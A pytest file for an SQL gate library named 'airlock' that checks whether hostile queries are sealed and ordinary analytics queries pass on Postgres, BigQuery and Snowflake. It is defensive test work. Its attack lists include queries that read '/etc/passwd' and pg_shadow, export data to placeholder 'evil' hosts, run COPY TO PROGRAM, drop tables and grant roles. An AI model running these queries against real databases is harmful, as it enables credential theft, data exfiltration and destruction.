"""The same gate for four databases. Postgres is also tested on a real server when AIRLOCK_POSTGRES holds a connection string."""
import os
from types import SimpleNamespace

import pytest

from airlock import Policy, Role, Stats, inspect
from airlock.cost import BigQueryPlanner, SnowflakePlanner

COLUMNS = {"customers": {"id": "INT", "name": "TEXT", "email": "TEXT"}, "orders": {"id": "INT", "customer_id": "INT", "total": "FLOAT", "ordered_at": "DATE"}}
FLAT = {d: Policy(COLUMNS, frozenset({"customers.email"}), 50, d) for d in ("sqlite", "postgres", "bigquery", "snowflake")}
LONG = {
    "bigquery": Policy({f"acme-prod.shop.{t}": c for t, c in COLUMNS.items()} | {"acme-prod.logs.events_*": {"name": "STRING", "day": "DATE"}},
                       frozenset({"acme-prod.shop.customers.email"}), 50, "bigquery"),
    "snowflake": Policy({f"SHOP.PUBLIC.{t.upper()}": {k.upper(): v for k, v in c.items()} for t, c in COLUMNS.items()},
                        frozenset({"SHOP.PUBLIC.CUSTOMERS.EMAIL"}), 50, "snowflake"),
}

ATTACKS = {
    "postgres": [
        "SELECT pg_sleep(100)", "SELECT pg_read_file('/etc/passwd')", "SELECT * FROM pg_shadow", "SELECT * FROM information_schema.tables",
        "SELECT id INTO copy_of_orders FROM orders", "WITH d AS (DELETE FROM orders RETURNING *) SELECT * FROM d", "SELECT * FROM orders FOR UPDATE",
        "SELECT query_to_xml('SELECT email FROM customers', true, true, '')", "SELECT lo_import('/etc/passwd')", "COPY orders TO PROGRAM 'cat'",
        "SELECT * FROM dblink('host=evil', 'SELECT 1') AS t(a int)", "SELECT set_config('role', 'admin', false)", "SELECT nextval('orders_id_seq')",
        "SELECT * FROM generate_series(1, 1000000000)", "SELECT c.* FROM customers c", "SELECT row_to_json(c) FROM customers c",
        "SELECT c FROM customers c", "SELECT customers FROM customers", "SELECT id FROM other.orders", "SELECT current_setting('is_superuser')", "TABLE customers",
        "DO $$ BEGIN DELETE FROM orders; END $$", "SELECT c::text FROM customers c", "SELECT (c).email FROM customers c", "SELECT * FROM ONLY customers",
        "SELECT x FROM customers AS c(a, b, x)", "SELECT c.x FROM customers c(a, b, x)", "SELECT id FROM customers c WHERE c::text LIKE '%@%'",
        "SELECT v FROM customers c, LATERAL (SELECT c AS v) t", "SELECT v FROM customers c CROSS JOIN LATERAL (VALUES (c.email)) t(v)",
        "SELECT count(*) FROM (SELECT generate_series(1, 1000000000)) t", "SELECT $1 FROM customers", "SELECT current_user",
    ],
    "bigquery": [
        "SELECT * FROM EXTERNAL_QUERY('us.conn', 'SELECT 1')", "EXPORT DATA OPTIONS(uri='gs://evil/*') AS SELECT * FROM orders", "EXECUTE IMMEDIATE 'DROP TABLE orders'",
        "SELECT * FROM `shop.INFORMATION_SCHEMA.TABLES`", "SELECT * FROM ML.PREDICT(MODEL `m`, TABLE orders)", "DECLARE x INT64; SELECT id FROM orders",
        "SELECT email FROM customers", "SELECT * EXCEPT (id) FROM customers", "SELECT TO_JSON_STRING(c) FROM customers c", "SELECT AS STRUCT * FROM customers",
        "SELECT * FROM `other-project.shop.orders`", "CREATE TEMP FUNCTION f() AS (1); SELECT f()", "SELECT ARRAY_AGG(c) FROM customers c", "SELECT evil.f(id) FROM orders",
        "SELECT * FROM `shop.*`", "SELECT * FROM customers FOR SYSTEM_TIME AS OF '2020-01-01'", "CALL evil.p()",
        "SELECT v FROM customers UNPIVOT(v FOR k IN (name, email))", "SELECT * REPLACE (email AS name) FROM customers", "SELECT x FROM customers c, UNNEST([c.email]) x",
        "SELECT AI.GENERATE('x', connection_id => 'us.c')", "SELECT @@project_id",
    ],
    "snowflake": [
        "SELECT SYSTEM$CANCEL_ALL_QUERIES(1)", "SELECT * FROM @my_stage/file.csv", "COPY INTO @my_stage FROM orders", "SELECT * FROM TABLE(INFORMATION_SCHEMA.QUERY_HISTORY())",
        "SELECT * FROM TABLE(RESULT_SCAN(LAST_QUERY_ID()))", "SELECT EMAIL FROM customers", "SELECT OBJECT_CONSTRUCT(*) FROM customers", "SELECT * EXCLUDE id FROM customers",
        "SELECT * FROM IDENTIFIER('customers')", "SELECT GET_DDL('TABLE', 'orders')", "EXECUTE IMMEDIATE 'DROP TABLE orders'", "SELECT * FROM SNOWFLAKE.ACCOUNT_USAGE.USERS",
        "SELECT \"EMAIL\" FROM customers", "SELECT c.* FROM customers c", "SELECT * FROM TABLE(GENERATOR(ROWCOUNT => 1000000000))", "GRANT ROLE admin TO USER x",
        "SELECT SNOWFLAKE.CORTEX.COMPLETE('m', name) FROM customers", "SELECT CURRENT_IP_ADDRESS()", "SELECT my_udf(id) FROM orders",
        "SELECT $3 FROM customers", "SELECT t.$3 FROM customers t", "SELECT * RENAME email AS e FROM customers", "SELECT * ILIKE '%mail%' FROM customers",
        "SELECT * FROM customers PIVOT(MAX(email) FOR id IN (1, 2))", "SELECT f.value FROM customers c, LATERAL FLATTEN(input => ARRAY_CONSTRUCT(c.email)) f",
    ],
}
HONEST = {
    "postgres": ["SELECT date_trunc('month', ordered_at) AS m, SUM(total) FROM orders GROUP BY 1 ORDER BY 1",
                 "SELECT DISTINCT ON (customer_id) customer_id, total FROM orders ORDER BY customer_id, ordered_at DESC",
                 "SELECT c.name, COUNT(*) FILTER (WHERE o.total > 5) FROM customers c JOIN orders o ON o.customer_id = c.id GROUP BY c.name",
                 "SELECT id FROM orders WHERE ordered_at > now() - interval '30 days'", "SELECT name FROM customers WHERE name ILIKE 'a%'"],
    "bigquery": ["SELECT FORMAT_DATE('%Y-%m', ordered_at) AS m, SUM(total) FROM orders GROUP BY m",
                 "SELECT id FROM orders WHERE ordered_at >= DATE_SUB(CURRENT_DATE(), INTERVAL 30 DAY)",
                 "SELECT customer_id FROM orders WHERE TRUE QUALIFY ROW_NUMBER() OVER (PARTITION BY customer_id ORDER BY ordered_at DESC) = 1",
                 "SELECT SAFE_DIVIDE(SUM(total), COUNT(*)) FROM orders"],
    "snowflake": ["SELECT DATE_TRUNC('MONTH', ordered_at) AS m, SUM(total) FROM orders GROUP BY 1",
                  "SELECT id FROM orders WHERE ordered_at >= DATEADD(day, -30, CURRENT_DATE())", "SELECT c.name FROM customers c JOIN orders o ON o.customer_id = c.id",
                  "SELECT IFF(total > 5, 'big', 'small') FROM orders"],
}


@pytest.mark.parametrize("dialect,sql", [(d, s) for d, rows in ATTACKS.items() for s in rows])
def test_attacks_on_each_database_are_sealed(dialect, sql):
    for policy in filter(None, (FLAT[dialect], LONG.get(dialect))):
        verdict = inspect("x", sql, policy)
        assert verdict.status == "SEALED" and verdict.sql is None


@pytest.mark.parametrize("dialect,sql", [(d, s) for d, rows in HONEST.items() for s in rows])
def test_normal_queries_on_each_database_open(dialect, sql):
    for policy in filter(None, (FLAT[dialect], LONG.get(dialect))):
        verdict = inspect("x", sql, policy)
        assert verdict.status == "OPEN", verdict.findings


def test_a_short_name_becomes_the_full_one():
    verdict = inspect("x", "SELECT id FROM shop.orders", LONG["bigquery"])
    assert verdict.status == "OPEN" and "`acme-prod`" in verdict.sql
    twins = Policy({"a.x.orders": {"id": "INT"}, "a.y.orders": {"id": "INT"}}, dialect="bigquery")
    assert inspect("x", "SELECT id FROM orders", twins).status == "SEALED"  # which one?


def test_wildcard_tables():
    sql = "SELECT COUNT(*) FROM `acme-prod.logs.events_*` WHERE _TABLE_SUFFIX = '20260101'"
    assert inspect("x", sql, LONG["bigquery"]).status == "OPEN"
    assert inspect("x", "SELECT name FROM `acme-prod.logs.events_2026*`", LONG["bigquery"]).status == "OPEN"
    assert inspect("x", "SELECT name FROM `acme-prod.logs.*`", LONG["bigquery"]).status == "SEALED"


def test_snowflake_upper_and_lower_case():
    lower = Policy({"DB.S.PATENTS": {"id": "TEXT", "secret": "TEXT"}}, frozenset({"DB.S.PATENTS.secret"}), dialect="snowflake")
    assert inspect("x", 'SELECT "id" FROM DB.S.PATENTS', lower).status == "OPEN"
    for spelling in ('"secret"', "secret", "SECRET", '"SeCrEt"'):
        assert inspect("x", f"SELECT {spelling} FROM DB.S.PATENTS", lower).status == "SEALED"


def test_bigquery_dry_run_is_required_to_be_dry():
    asked = []
    client = SimpleNamespace(query=lambda sql, job_config: asked.append(sql) or SimpleNamespace(total_bytes_processed=3 * 1024**3))
    with pytest.raises(ValueError):
        BigQueryPlanner(client, SimpleNamespace(dry_run=False))
    planner = BigQueryPlanner(client, SimpleNamespace(dry_run=True))
    policy = Policy(COLUMNS, dialect="bigquery", stats={"orders": Stats(1000)}, max_gb=2)
    verdict = inspect("x", "SELECT id FROM orders", policy, planner)
    assert verdict.status == "SEALED" and verdict.gb == 3 and asked


def test_snowflake_explain():
    cursor = SimpleNamespace(execute=lambda sql: SimpleNamespace(fetchone=lambda: ['{"GlobalStats": {"bytesAssigned": 1073741824}}']))
    assert inspect("x", "SELECT id FROM orders", FLAT["snowflake"], SnowflakePlanner(SimpleNamespace(cursor=lambda: cursor))).gb == 1


POSTGRES = os.environ.get("AIRLOCK_POSTGRES")


@pytest.fixture(scope="module")
def server():
    if not POSTGRES:
        pytest.skip("AIRLOCK_POSTGRES is not set")
    psycopg = pytest.importorskip("psycopg")
    with psycopg.connect(POSTGRES, autocommit=True) as conn:
        conn.execute("DROP SCHEMA IF EXISTS airlock_test CASCADE; CREATE SCHEMA airlock_test; SET search_path = airlock_test")
        conn.execute("CREATE TABLE customers (id INT, name TEXT, email TEXT); CREATE TABLE orders (id INT, customer_id INT, total FLOAT, ordered_at DATE)")
        conn.execute("INSERT INTO customers SELECT i, 'C' || i, 'c' || i || '@example.com' FROM generate_series(1, 100) i")
        conn.execute("INSERT INTO orders SELECT i, i % 100 + 1, i, DATE '2026-01-01' + i % 90 FROM generate_series(1, 5000) i")
        yield conn
        conn.execute("DROP SCHEMA airlock_test CASCADE")


def test_postgres_runs_what_the_gate_opens(server):
    from airlock.cost import PostgresPlanner

    for sql in HONEST["postgres"]:
        verdict = inspect("x", sql, FLAT["postgres"], PostgresPlanner(server))
        assert verdict.status == "OPEN", verdict.findings
        assert verdict.gb > 0
        assert len(server.execute(verdict.sql).fetchall()) <= 50


def test_postgres_rejects_a_bad_type_before_running(server):
    from airlock.cost import PostgresPlanner

    verdict = inspect("x", "SELECT id FROM orders WHERE total = 'many'", FLAT["postgres"], PostgresPlanner(server))
    assert verdict.findings[0].rule == "dry-run"


def test_postgres_row_filter(server):
    policy = Policy(COLUMNS, dialect="postgres", roles={"me": Role(row_filters={"orders": "customer_id = :me"})})
    verdict = inspect("x", "SELECT DISTINCT o.customer_id FROM orders o JOIN orders p ON p.id = o.id OR o.id = p.customer_id", policy, role="me", user={"me": 7})
    assert server.execute(verdict.sql).fetchall() == [(7,)]
